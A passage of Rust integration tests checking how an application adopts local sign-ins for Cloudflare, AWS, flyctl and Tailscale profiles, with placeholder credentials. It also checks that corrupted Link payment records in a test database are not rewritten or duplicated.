    next(&mut studio, IntegrationResult::LocalSigninAdopted { adopted: true, saved: Vec::new(), account_label: Some("octo-home".into()), fault: None }).await;
    asked.await.unwrap().unwrap();
    assert_eq!(account(&cloudflare), "octo-home");
    // One signed in already that is not replaced stays so only on a check of
    // its own.
    let asked = send(ADOPT, json!({ "integration_id": "cloudflare", "profile_id": cloudflare }));
    next(&mut studio, not(LocalSigninFault::Rejected)).await;
    assert!(matches!(next(&mut studio, IntegrationResult::Probed { found: true, ok: true, reason: None }).await, IntegrationOp::Probe { .. }));
    assert_eq!(asked.await.unwrap().unwrap()["output"]["ok"], false);
    assert_eq!(state(&cloudflare), "ok");
    let asked = send(ADOPT, json!({ "integration_id": "cloudflare", "profile_id": cloudflare }));
    next(&mut studio, not(LocalSigninFault::Rejected)).await;
    next(&mut studio, IntegrationResult::Probed { found: true, ok: false, reason: Some("its test failed: not signed in".into()) }).await;
    asked.await.unwrap().unwrap();
    assert_eq!(state(&cloudflare), "expired");

    // Sent, and never answered as it should be (its machine gone, or silent):
    // the profile may hold either sign-in, so it names nobody and is not
    // checked yet.
    let odd = |id: String| NodeFrame::ReaderRunResult(serde_json::from_value(json!({ "id": id, "outcome": "ok" })).unwrap());
    let signed_in = async |studio: &mut StandIn, label: &str| {
        let asked = send(ADOPT, json!({ "integration_id": "cloudflare", "profile_id": cloudflare }));
        next(studio, IntegrationResult::LocalSigninAdopted { adopted: true, saved: Vec::new(), account_label: Some(label.into()), fault: None }).await;
        asked.await.unwrap().unwrap();
        assert_eq!((state(&cloudflare).as_str(), account(&cloudflare).as_str()), ("ok", label));
    };
    signed_in(&mut studio, "old@example.com").await;
    let asked = send(ADOPT, json!({ "integration_id": "cloudflare", "profile_id": cloudflare }));
    let order = tokio::time::timeout(QUICK, studio.until("the adoption", order_of)).await.unwrap();
    studio.send(&odd(order.id)).await;
    assert!(asked.await.unwrap().is_err());
    assert_eq!((state(&cloudflare).as_str(), account(&cloudflare).as_str()), ("unchecked", ""));
    assert_eq!(row(&cloudflare)["health_consecutive_failures"].as_u64().unwrap_or_default(), 0);
    // Asked again and signed in while the first waited: its end, however
    // late, says nothing of the newer sign-in.
    signed_in(&mut studio, "old@example.com").await;
    let asked = send(ADOPT, json!({ "integration_id": "cloudflare", "profile_id": cloudflare }));
    let order = tokio::time::timeout(QUICK, studio.until("the adoption", order_of)).await.unwrap();
    tokio::time::sleep(Duration::from_millis(5)).await;
    signed_in(&mut studio, "new@example.com").await;
    studio.send(&odd(order.id)).await;
    assert!(asked.await.unwrap().is_err());
    assert_eq!((state(&cloudflare).as_str(), account(&cloudflare).as_str()), ("ok", "new@example.com"));
    // Only checked while it waited, which says nothing of whose sign-in the
    // check found: it names nobody, as with no check.
    signed_in(&mut studio, "old@example.com").await;
    let asked = send(ADOPT, json!({ "integration_id": "cloudflare", "profile_id": cloudflare }));
    let order = tokio::time::timeout(QUICK, studio.until("the adoption", order_of)).await.unwrap();
    tokio::time::sleep(Duration::from_millis(5)).await;
    let tested = send("integration.profile_test", json!({ "integration_id": "cloudflare", "profile_id": cloudflare }));
    next(&mut studio, IntegrationResult::Probed { found: true, ok: true, reason: None }).await;
    tested.await.unwrap().unwrap();
    assert_eq!((state(&cloudflare).as_str(), account(&cloudflare).as_str()), ("ok", "old@example.com"));
    studio.send(&odd(order.id)).await;
    assert!(asked.await.unwrap().is_err());
    assert_eq!((state(&cloudflare).as_str(), account(&cloudflare).as_str()), ("unchecked", ""));
    // Moved while it was asked: what is on the machine it left says nothing
    // of it.
    signed_in(&mut studio, "old@example.com").await;
    let asked = send(ADOPT, json!({ "integration_id": "cloudflare", "profile_id": cloudflare }));
    let order = tokio::time::timeout(QUICK, studio.until("the adoption", order_of)).await.unwrap();
    client.done("integration.profile_update", json!({ "profile": cloudflare, "node": old_id }));
    studio.send(&odd(order.id)).await;
    assert!(asked.await.unwrap().is_err());
    assert_eq!(account(&cloudflare), "old@example.com");
    // Never sent, to a machine that takes no such order: nothing changed.
    let refused = client.cmd(ADOPT, json!({ "integration_id": "cloudflare", "profile_id": cloudflare })).unwrap_err();
    assert!(refused.to_string().contains("Attic runs a pill.dev from before"), "{refused}");
    assert_eq!(account(&cloudflare), "old@example.com");
    client.done("integration.profile_update", json!({ "profile": cloudflare, "node": id }));

    // AWS's key ID is sealed on its machine: planned as a secret there, for
    // the check and every run after. It does not say whose it is, so the
    // name of the one before goes.
    client.done("integration.profile_update", json!({ "profile": aws, "account_label": "the-account-before" }));
    let asked = send(ADOPT, json!({ "integration_id": "aws", "profile_id": aws }));
    let saved = words(&["AWS_ACCESS_KEY_ID", "AWS_SECRET_ACCESS_KEY"]);
    let IntegrationOp::ProfileLocalSigninAdopt { run, .. } = next(&mut studio, IntegrationResult::LocalSigninAdopted { adopted: true, saved: saved.clone(), account_label: None, fault: None }).await else { panic!("an adoption") };
    assert!(saved.iter().all(|name| run.secret_envs.contains(name)) && !run.profile_env.contains_key("AWS_ACCESS_KEY_ID"), "{run:?}");
    assert_eq!(asked.await.unwrap().unwrap()["output"]["saved_keys"], json!(saved));
    assert_eq!((state(&aws).as_str(), account(&aws).as_str()), ("ok", ""));
    client.done("integration.profile_update", json!({ "profile": aws, "provider": "access_key", "fields": { "access_key_id": "AKIAEXAMPLE000000001" } }));
    client.done("integration.profile_update", json!({ "profile": planetscale, "fields": { "organization": "acme", "service_token_id": "abc" } }));
    for (integration, profile, why) in [("aws", &aws, "values of its own"), ("planetscale", &planetscale, "values of its own"), ("cloudflare", &typed, "signs in another way")] {
        let refused = client.cmd(ADOPT, json!({ "integration_id": integration, "profile_id": profile })).unwrap_err();
        assert!(refused.to_string().contains(why), "{integration}: {refused}");
    }
    // Beside a sign-in of its own, a copied token goes where a pasted one
    // does: a profile naming no way takes it, one that signs in the other
    // way never.
    let asked = send(DETECT, json!({ "integration_id": "flyctl", "node_id": id }));
    next(&mut studio, IntegrationResult::LocalSigninDetected { found: true, account_hint: None, detail: None }).await;
    assert_eq!(asked.await.unwrap().unwrap()["output"]["provider_hint"], "api_token");
    client.done("integration.connect", json!({ "integration_id": "flyctl", "default_node": id }));
    let mut fly = |name: &str, provider: Option<&str>| {
        let mut args = json!({ "integration_id": "flyctl", "name": name, "slug": name.to_lowercase() });
        if let Some(provider) = provider {
            args["provider"] = json!(provider);
        }
        client.created("integration.profile_add", args)
    };
    let (copied, browser) = (fly("Copied", None), fly("Browser", Some("browser")));
    let asked = send(ADOPT, json!({ "integration_id": "flyctl", "profile_id": copied }));
    let IntegrationOp::ProfileLocalSigninAdopt { run, .. } = next(&mut studio, IntegrationResult::LocalSigninAdopted { adopted: true, saved: words(&["FLY_API_TOKEN"]), account_label: None, fault: None }).await else { panic!("an adoption") };
    assert_eq!(run.required_secret_envs, words(&["FLY_API_TOKEN"]));
    assert_eq!(asked.await.unwrap().unwrap()["output"]["ok"], true);
    let refused = client.cmd(ADOPT, json!({ "integration_id": "flyctl", "profile_id": browser })).unwrap_err();
    assert!(refused.to_string().contains("signs in another way"), "{refused}");
    // Tailscale's own check runs nothing: its machine's word alone.
    let asked = send(ADOPT, json!({ "integration_id": "tailscale", "profile_id": tailscale }));
    next(&mut studio, not(LocalSigninFault::NotFound)).await;
    assert_eq!(asked.await.unwrap().unwrap()["output"]["ok"], false);
    assert_ne!(state(&tailscale), "ok");
    // Up, then once not answering: that may pass, so it stays as it was,
    // whatever the words shown for it.
    let asked = send(ADOPT, json!({ "integration_id": "tailscale", "profile_id": tailscale }));
    next(&mut studio, IntegrationResult::LocalSigninAdopted { adopted: true, saved: Vec::new(), account_label: None, fault: None }).await;
    asked.await.unwrap().unwrap();
    assert_eq!(state(&tailscale), "ok");
    let asked = send(ADOPT, json!({ "integration_id": "tailscale", "profile_id": tailscale }));
    next(&mut studio, not(LocalSigninFault::Unreachable)).await;
    let said = asked.await.unwrap().unwrap()["output"].clone();
    assert!(said["error"].as_str().unwrap().contains("Check again") && !said["error"].as_str().unwrap().contains("Try again"), "{said}");
    assert_eq!((state(&tailscale).as_str(), row(&tailscale)["health_consecutive_failures"].as_u64()), ("ok", Some(1)));
    quiet(&mut studio, "nothing more was asked").await;
}

/// A payment that cannot be read is no word that there is none: a request
/// whose ask is answered and that is still said to wait writes nothing.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_settled_link_payment_that_cannot_be_read_is_not_written_again() {
    let h = LinkHub::start("integrations-link-payment-unread").await;
    let id = "lsrq_471";
    h.says(0, id, "pending_approval").await.unwrap();
    h.says(0, id, "approved").await.unwrap();
    let (asks, payments) = (h.asks(id).await, h.payments().await);
    assert_eq!((payments.len(), payments[0].status), (1, pill_proto::OutwardActionStatus::Resolved));

    let db = rusqlite::Connection::open(&h.record).unwrap();
    db.busy_timeout(Duration::from_secs(5)).unwrap();
    let action = payments[0].id.as_str();
    let kept: String = db.query_row("SELECT body FROM r_outward_action WHERE id = ?1", [action], |row| row.get(0)).unwrap();
    db.execute("UPDATE r_outward_action SET body = json_set(body, '$.summary', 7) WHERE id = ?1", [action]).unwrap();
    assert!(h.hub.record.read(|store| store.all::<pill_proto::OutwardAction>()).await.is_err(), "not to be read");
    for status in ["pending_approval", "created"] {
        let told = h.says(1, id, status).await.unwrap();
        assert_eq!((told.get("pill_ask_id"), told.get("pill_outward_id")), (Some(&json!(asks[0].id)), None), "{status}: {told:?}");
    }
    db.execute("UPDATE r_outward_action SET body = ?2 WHERE id = ?1", [action, &kept]).unwrap();
    assert_eq!((h.asks(id).await, h.payments().await), (asks, payments));
}

/// Nor is a yes of Link's for a request nothing was asked about, when what may
/// be its payment cannot be read and Link cannot be asked again: it may be one
/// that was cancelled, so nothing is written of it, and its thread is told so.
/// Another request's that cannot be read is no such doubt: it is written.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_that_can_be_held_against_nothing_writes_no_payment() {
    let h = LinkHub::start("integrations-link-yes-unread").await;
    h.says(0, "lsrq_472", "pending_approval").await.unwrap();
    let payments = h.payments().await;
    assert_eq!(payments.len(), 1);

    let db = rusqlite::Connection::open(&h.record).unwrap();
    db.busy_timeout(Duration::from_secs(5)).unwrap();
    let action = payments[0].id.as_str();
    let kept: String = db.query_row("SELECT body FROM r_outward_action WHERE id = ?1", [action], |row| row.get(0)).unwrap();
    db.execute("UPDATE r_outward_action SET body = json_set(body, '$.references[0]', 'lsrq_473', '$.summary', 7) WHERE id = ?1", [action]).unwrap();
    let told = h.says(1, "lsrq_473", "approved").await.unwrap();
    db.execute("UPDATE r_outward_action SET body = ?2 WHERE id = ?1", [action, &kept]).unwrap();
    assert_eq!(h.payments().await, payments, "nothing is written of it: {told:?}");
    assert_eq!((told.get("pill_hold"), told.get("pill_outward_id")), (Some(&json!("yes_unconfirmed")), None), "{told:?}");

    db.execute("UPDATE r_outward_action SET body = json_set(body, '$.summary', 7) WHERE id = ?1", [action]).unwrap();
    let told = h.says(1, "lsrq_630", "approved").await.unwrap();
    db.execute("UPDATE r_outward_action SET body = ?2 WHERE id = ?1", [action, &kept]).unwrap();
    let (firsts, made): (Vec<_>, Vec<_>) = h.payments().await.into_iter().partition(|payment| payment.id == payments[0].id);
    assert_eq!(firsts, payments, "the other's is left as it was");
    assert_eq!(made.len(), 1, "{made:?}");
    assert_eq!((made[0].references[0].as_str(), made[0].thread.as_ref(), made[0].status), ("lsrq_630", Some(&h.threads[1]), pill_proto::OutwardActionStatus::Resolved), "{made:?}");
    assert_eq!((told.get("pill_hold"), told.get("pill_outward_id")), (None, Some(&json!(made[0].id))), "{told:?}");
}
